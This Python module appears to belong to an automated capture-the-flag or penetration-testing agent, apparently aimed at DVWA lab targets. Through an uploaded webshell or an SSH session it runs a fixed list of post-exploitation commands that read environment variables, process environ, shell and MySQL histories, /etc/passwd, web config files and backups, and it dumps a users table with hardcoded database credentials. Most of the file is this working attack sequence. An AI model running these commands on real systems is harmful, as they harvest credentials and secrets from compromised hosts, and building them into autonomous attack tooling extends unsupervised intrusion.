#!/usr/bin/env python3
"""
Flag hunter: a systematic, low-noise search for flags through an existing
foothold (uploaded webshell or SSH session).

Every command is short and bounded so a stuck HTTP worker cannot hang the
engagement.  Output is scanned for flag-shaped strings, including base64
layers, and stored as facts plus validated evidence.
"""
from __future__ import annotations

from typing import Any, Dict, List, Optional
from urllib.parse import quote

from ..planner import Context, Skill
from ..protocol import Result
from ..skillpack import extract_flags

HUNT: List[Dict[str, str]] = [
    {"label": "identity", "cmd": "id; uname -a; hostname; cat /etc/os-release 2>/dev/null | head -3"},
    {"label": "env", "cmd": "env | sort"},
    {"label": "flag_files", "cmd": "find / -xdev -iname '*flag*' 2>/dev/null | grep -vE '^/(proc|sys|usr/share|usr/lib)' | head -30"},
    {"label": "common_paths", "cmd": "ls -la /home /root /tmp /var/tmp /dev/shm 2>&1; cat /home/*/user.txt /home/*/flag* /root/flag.txt /root/root.txt /flag /flag.txt 2>&1"},
    {"label": "web_flags", "cmd": "cat /var/www/html/hackable/flags/*.php 2>/dev/null; ls -la /var/www/html/hackable/flags 2>&1"},
    {"label": "config", "cmd": "cat /var/www/html/config/config.inc.php /var/www/html/config/*.bak 2>&1 | head -60"},
    {"label": "uploads", "cmd": "ls -la /var/www/html/hackable/uploads 2>&1; for f in /var/www/html/hackable/uploads/*; do echo \"--- $f\"; head -c 400 \"$f\" 2>/dev/null; echo; done"},
    {"label": "history", "cmd": "cat ~/.bash_history ~/.zsh_history ~/.mysql_history /root/.bash_history 2>/dev/null | tail -80"},
    {"label": "recent", "cmd": "find / -xdev -newermt '2026-12-01' -type f 2>/dev/null | grep -vE '^/(proc|sys|dev|run)' | head -60"},
    {"label": "grep_prefixes", "cmd": "timeout 20 grep -rEIl 'ICSS\\{|THM\\{|FLAG\\{|flag\\{|CTF\\{|HTB\\{|OWASP\\{' /var/www /etc /opt /srv /home /tmp /var/log /var/lib/php /var/backups 2>/dev/null | head -20"},
    {"label": "base64_blobs", "cmd": "timeout 15 grep -rhoE '[A-Za-z0-9+/]{20,}={0,2}' /var/www/html 2>/dev/null | head -30"},
    {"label": "passwd_shadow", "cmd": "cat /etc/passwd; ls -la /etc/shadow /etc/sudoers /etc/sudoers.d 2>&1"},
    {"label": "proc_environ", "cmd": "for p in 1 $$; do echo \"--- pid $p\"; tr '\\0' '\\n' < /proc/$p/environ 2>&1 | head -40; done"},
    {"label": "db", "cmd": "mysql -u app -pvulnerables -h 127.0.0.1 -e 'show databases; show tables from dvwa; select * from dvwa.users;' 2>&1 | head -80"},
]


class FlagHunterSkill(Skill):
    name = "flag_hunter"
    description = "Hunt flags through a webshell or SSH foothold using bounded commands."
    max_steps = len(HUNT)

    def __init__(self):
        self._i = 0
        self.found: List[str] = []

    def _mode(self, ctx: Context) -> Optional[str]:
        if ctx.fact("webshell_url"):
            return "webshell"
        if ctx.fact("ssh_target"):
            return "ssh"
        return None

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        mode = self._mode(ctx)
        if not mode or self._i >= len(HUNT) or ctx.fact("flag"):
            return None
        entry = HUNT[self._i]
        if mode == "webshell":
            url = str(ctx.fact("webshell_url")) + quote(entry["cmd"])
            return {"tool": "http_get", "target": url, "params": {"url": url}}
        return {"tool": "ssh_exec", "target": ctx.target, "params": {"cmd": entry["cmd"]}}

    def observe(self, ctx: Context, result: Result) -> None:
        label = HUNT[self._i]["label"] if self._i < len(HUNT) else "unknown"
        self._i += 1
        if result.status != "success":
            return
        text = result.data.get("text", "") or ""
        flags = extract_flags(text)
        if flags:
            for flag in flags:
                if flag not in self.found:
                    self.found.append(flag)
            existing = list(ctx.fact("flags") or [])
            merged = sorted(set(existing) | set(self.found))
            ctx.set_fact("flags", merged, source=self.name)
            ctx.set_fact("flag", merged[0], source=self.name)
            ctx.validator.add(
                title=f"flag: captured via {label}",
                evidence=text[-1500:],
                proof_level=3,
            )
        else:
            ctx.set_fact(f"hunt_{label}", text[:1000], source=self.name)

    def done(self, ctx: Context) -> bool:
        return self._i >= len(HUNT) or bool(ctx.fact("flag")) or self._mode(ctx) is None
